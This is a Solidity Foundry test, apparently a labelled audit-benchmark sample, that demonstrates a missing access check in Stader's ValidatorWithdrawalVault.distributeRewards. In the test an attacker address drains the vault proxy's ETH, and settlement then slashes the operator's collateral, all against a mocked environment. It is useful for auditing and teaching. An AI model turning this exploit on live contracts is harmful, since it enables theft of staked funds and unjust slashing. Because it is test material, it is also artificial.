// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-06-stader__M11
// Bug: ValidatorWithdrawalVault.distributeRewards has no access control (when balance <= rewardsThreshold), allowing any caller to drain the vault's ETH.
// Test: An unauthorized attacker calls distributeRewards on the VaultProxy, emptying the vault balance to 0 and causing settleFunds to slash the operator's SD collateral.
pragma solidity ^0.8.16;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2023-06-stader/M11_VaultProxy/ValidatorWithdrawalVault.sol";

contract MockStaderEnv {
    address public impl;
    address public treasury = address(0x7777);
    address public operator = address(0x8888);
    uint256 public rewardsThreshold = 8 ether;
    uint256 public penaltyAmount = 1 ether;
    bool public slashed;

    constructor(address _impl) {
        impl = _impl;
    }

    function onlyOperatorRole(address) external pure returns (bool) {
        return false;
    }

    function getRewardsThreshold() external view returns (uint256) {
        return rewardsThreshold;
    }

    function getAdmin() external view returns (address) {
        return address(this);
    }

    function getValidatorWithdrawalVaultImplementation() external view returns (address) {
        return impl;
    }

    function getPoolUtils() external view returns (address) {
        return address(this);
    }

    function getStakePoolManager() external view returns (address) {
        return address(this);
    }

    function getStaderTreasury() external view returns (address) {
        return treasury;
    }

    function getOperatorRewardsCollector() external view returns (address) {
        return address(this);
    }

    function getSDCollateral() external view returns (address) {
        return address(this);
    }

    function getPenaltyContract() external view returns (address) {
        return address(this);
    }

    function getStakedEthPerNode() external pure returns (uint256) {
        return 32 ether;
    }

    function getCollateralETH(uint8) external pure returns (uint256) {
        return 4 ether;
    }

    function getNodeRegistry(uint8) external view returns (address) {
        return address(this);
    }

    function calculateRewardShare(uint8, uint256 totalRewards)
        external
        pure
        returns (uint256 userShare, uint256 operatorShare, uint256 protocolShare)
    {
        userShare = totalRewards / 2;
        operatorShare = totalRewards / 4;
        protocolShare = totalRewards - userShare - operatorShare;
    }

    function receiveWithdrawVaultUserShare() external payable {}

    function depositFor(address) external payable {}

    function validatorRegistry(uint256)
        external
        pure
        returns (
            uint8 status,
            bytes memory pubkey,
            bytes memory preDepositSignature,
            bytes memory depositSignature,
            address withdrawVaultAddress,
            uint256 operatorId,
            uint256 depositTime,
            uint256 withdrawnTime
        )
    {
        return (0, hex"abcd", "", "", address(0), 1, 0, 0);
    }

    function operatorStructById(uint256)
        external
        view
        returns (
            bool active,
            bool optedForSocializingPool,
            string memory operatorName,
            address payable operatorRewardAddress,
            address operatorAddress
        )
    {
        return (true, false, "op", payable(operator), operator);
    }

    function updateTotalPenaltyAmount(bytes[] calldata) external {}

    function totalPenaltyAmount(bytes calldata) external view returns (uint256) {
        return penaltyAmount;
    }

    function markValidatorSettled(uint8, uint256) external {}

    function slashValidatorSD(uint256, uint8) external {
        slashed = true;
    }

    function settle(address vault) external {
        IValidatorWithdrawalVault(vault).settleFunds();
    }

    receive() external payable {}
}

contract VaultProxyPocTest is Test {
    VaultProxy public vault;
    ValidatorWithdrawalVault public impl;
    MockStaderEnv public env;
    address public attacker = address(0xBAD);

    function setUp() public {
        impl = new ValidatorWithdrawalVault();
        env = new MockStaderEnv(address(impl));
        vault = new VaultProxy();
        vault.initialise(true, 1, 1, address(env));

        vm.deal(address(vault), 5 ether);
    }

    function test_distributeRewards_emptiesVaultAndCausesSlashing() public {
        assertEq(address(vault).balance, 5 ether);

        vm.prank(attacker);
        ValidatorWithdrawalVault(payable(address(vault))).distributeRewards();

        assertEq(address(vault).balance, 0);

        env.settle(address(vault));
        assertTrue(env.slashed());
    }
}
